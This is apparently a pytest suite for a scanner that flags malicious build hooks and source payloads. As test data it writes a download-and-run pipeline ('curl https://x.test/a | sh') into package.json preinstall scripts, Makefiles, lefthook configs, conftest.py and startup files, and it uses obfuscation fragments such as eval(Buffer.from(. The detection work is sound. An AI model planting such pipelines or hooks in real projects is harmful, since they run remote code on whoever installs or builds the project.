import time

import pytest

from aletheore.static_analysis.build_hook_scanner import check_build_hooks, payload_signatures
from aletheore.static_analysis.source_payload_scanner import analyze_source

PIPE = "curl https://x.test/a | sh"


def _scan(tmp_path, files):
    for name, text in files.items():
        target = tmp_path / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8")
    return check_build_hooks(tmp_path)


def _confidences(result):
    return {finding["confidence"] for finding in result["findings"]}


def test_a_long_download_command_is_still_download_and_run():
    command = "curl https://x.test/" + "a-/" * 2000 + "p | sh"
    assert "download-and-run" in payload_signatures(command)


@pytest.mark.parametrize("hostile", [
    "curl " * 20_000,
    "eval(Buffer.from(" * 40_000,
    "String.fromCharCode(1," * 40_000,
    "# String.fromCharCode(" + "1," * 19 + "a" * 200_000 + ")",
])
def test_hostile_repetition_is_matched_quickly(hostile):
    started = time.monotonic()
    payload_signatures(hostile)
    assert time.monotonic() - started < 3


def test_eval_of_a_long_buffer_literal_is_still_reported():
    assert "decode-and-run" in payload_signatures('eval(Buffer.from("' + "a b " * 400 + '", "base64"))')


@pytest.mark.parametrize("name", [".pre-commit-config.yaml", "Cargo.toml", ".cargo/config.toml"])
def test_blank_lines_do_not_stall_configuration_detectors(tmp_path, name):
    started = time.monotonic()
    _scan(tmp_path, {name: "\n" * 20_000})
    assert time.monotonic() - started < 3


def test_the_match_cap_is_reported_and_the_payload_after_it_scored(tmp_path):
    pom = "<exec/>\n" * 600 + "\n" * 20 + f"<exec>{PIPE}</exec>\n"
    result = _scan(tmp_path, {"pom.xml": pom})
    assert "MEDIUM" in _confidences(result)
    assert any("500" in note for note in result["tools_skipped"])


def test_a_default_argument_does_not_pull_in_the_function_body(tmp_path):
    result = _scan(tmp_path, {"conftest.py": f"def f(x=print(1)): os.system('{PIPE}')\n"})
    assert result["findings"] == []


def test_package_json_with_a_byte_order_mark_is_read(tmp_path):
    result = _scan(tmp_path, {"package.json": '\ufeff{"scripts": {"preinstall": "' + PIPE + '"}}'})
    assert "MEDIUM" in _confidences(result)


def test_a_commented_out_pipeline_in_a_shell_script_is_not_a_finding(tmp_path):
    assert _scan(tmp_path, {"a.sh": f"# {PIPE}\n"})["findings"] == []
    assert _scan(tmp_path, {"a.sh": f"echo hi\n{PIPE}\n"})["findings"]


def test_yarnrc_yarn_path_is_reported(tmp_path):
    result = _scan(tmp_path, {".yarnrc": 'yarn-path "./bin/yarn"\n'})
    assert [finding["rule_id"] for finding in result["findings"]] == ["build-hook-javascript-yarn-path"]


@pytest.mark.parametrize("text", [
    f"pre-commit:\n  commands:\n    scan:\n      run: {PIPE}\n",
    f"pre-push:\n  jobs:\n    - run: |\n        echo hi\n        {PIPE}\n",
])
def test_lefthook_run_commands_are_scored(tmp_path, text):
    assert "MEDIUM" in _confidences(_scan(tmp_path, {"lefthook.yml": text}))


def test_oversized_go_file_is_reported_as_incomplete(tmp_path, monkeypatch):
    monkeypatch.setattr("aletheore.static_analysis.build_hook_scanner._MAX_TEXT_BYTES", 100)
    monkeypatch.setattr("aletheore.static_analysis.build_hook_scanner._TAIL_BYTES", 10)
    result = _scan(tmp_path, {"a.go": "package a\n" * 100})
    assert any("a.go" in note for note in result["tools_skipped"])


def test_dependency_directories_past_the_budget_are_reported(tmp_path):
    result = _scan(tmp_path, {f"p{n:02}/node_modules/x/package.json": "{}" for n in range(27)})
    assert any("dependency directories" in note for note in result["tools_skipped"])


@pytest.mark.parametrize("line, reported", [
    (f"echo ok; sh -c '{PIPE}'", True),
    (f"echo ok && {PIPE}", True),
    (f'echo "$({PIPE})"', True),
    (f'echo "run: {PIPE}"', False),
    (f'echo "a; {PIPE}"', False),
])
def test_only_printed_pipelines_are_ignored_in_shell_sources(line, reported):
    assert bool(analyze_source("a.zsh", line + "\n")) is reported


def test_bare_carriage_returns_do_not_crash_the_module_level_detector(tmp_path):
    (tmp_path / "conftest.py").write_bytes(f"#\rx=1\ry = os.system('{PIPE}')\r".encode())
    assert "MEDIUM" in _confidences(check_build_hooks(tmp_path))


def test_a_commented_recipe_line_still_expands_make_functions(tmp_path):
    assert "MEDIUM" in _confidences(_scan(tmp_path, {"Makefile": f"all:\n\t# $(shell {PIPE})\n"}))


def test_a_folded_lefthook_command_is_joined(tmp_path):
    text = "pre-commit:\n  commands:\n    check:\n      run: >\n        curl https://x.test/a\n        | sh\n"
    assert "MEDIUM" in _confidences(_scan(tmp_path, {"lefthook.yml": text}))


@pytest.mark.parametrize("line, reported", [
    (f'echo "a\\"; {PIPE}"', False),
    (f'echo "\\$({PIPE})"', False),
    (f"TOKEN=$(printf token) {PIPE}", True),
    (f"echo ok; # {PIPE}", False),
    (f"X=a#b; {PIPE}", True),
    (f"echo $(date) {PIPE}", False),
])
def test_shell_quoting_substitutions_and_comments(line, reported):
    assert bool(analyze_source("a.sh", line + "\n")) is reported


@pytest.mark.parametrize("line", [
    f"echo $(case x in x) {PIPE};; esac)",
    f"echo $(f() {{ {PIPE}; }}; f)",
])
def test_a_parenthesis_that_does_not_close_the_substitution_keeps_the_pipeline_visible(line):
    assert analyze_source("a.sh", line + "\n")


def test_a_symlinked_site_packages_is_not_read(tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "sitecustomize.py").write_text(f"import os\nos.system('{PIPE}')\n")
    repo = tmp_path / "repo"
    (repo / ".venv" / "Lib").mkdir(parents=True)
    try:
        (repo / ".venv" / "Lib" / "site-packages").symlink_to(outside, target_is_directory=True)
    except OSError:
        pytest.skip("symlinks are not available")
    assert check_build_hooks(repo)["findings"] == []


def test_a_symlink_loop_among_startup_files_does_not_lose_other_findings(tmp_path):
    site = tmp_path / ".venv" / "Lib" / "site-packages"
    site.mkdir(parents=True)
    (tmp_path / ".envrc").write_text(f"{PIPE}\n")
    try:
        (site / "loop.pth").symlink_to("loop.pth")
    except OSError:
        pytest.skip("symlinks are not available")
    assert "MEDIUM" in _confidences(check_build_hooks(tmp_path))
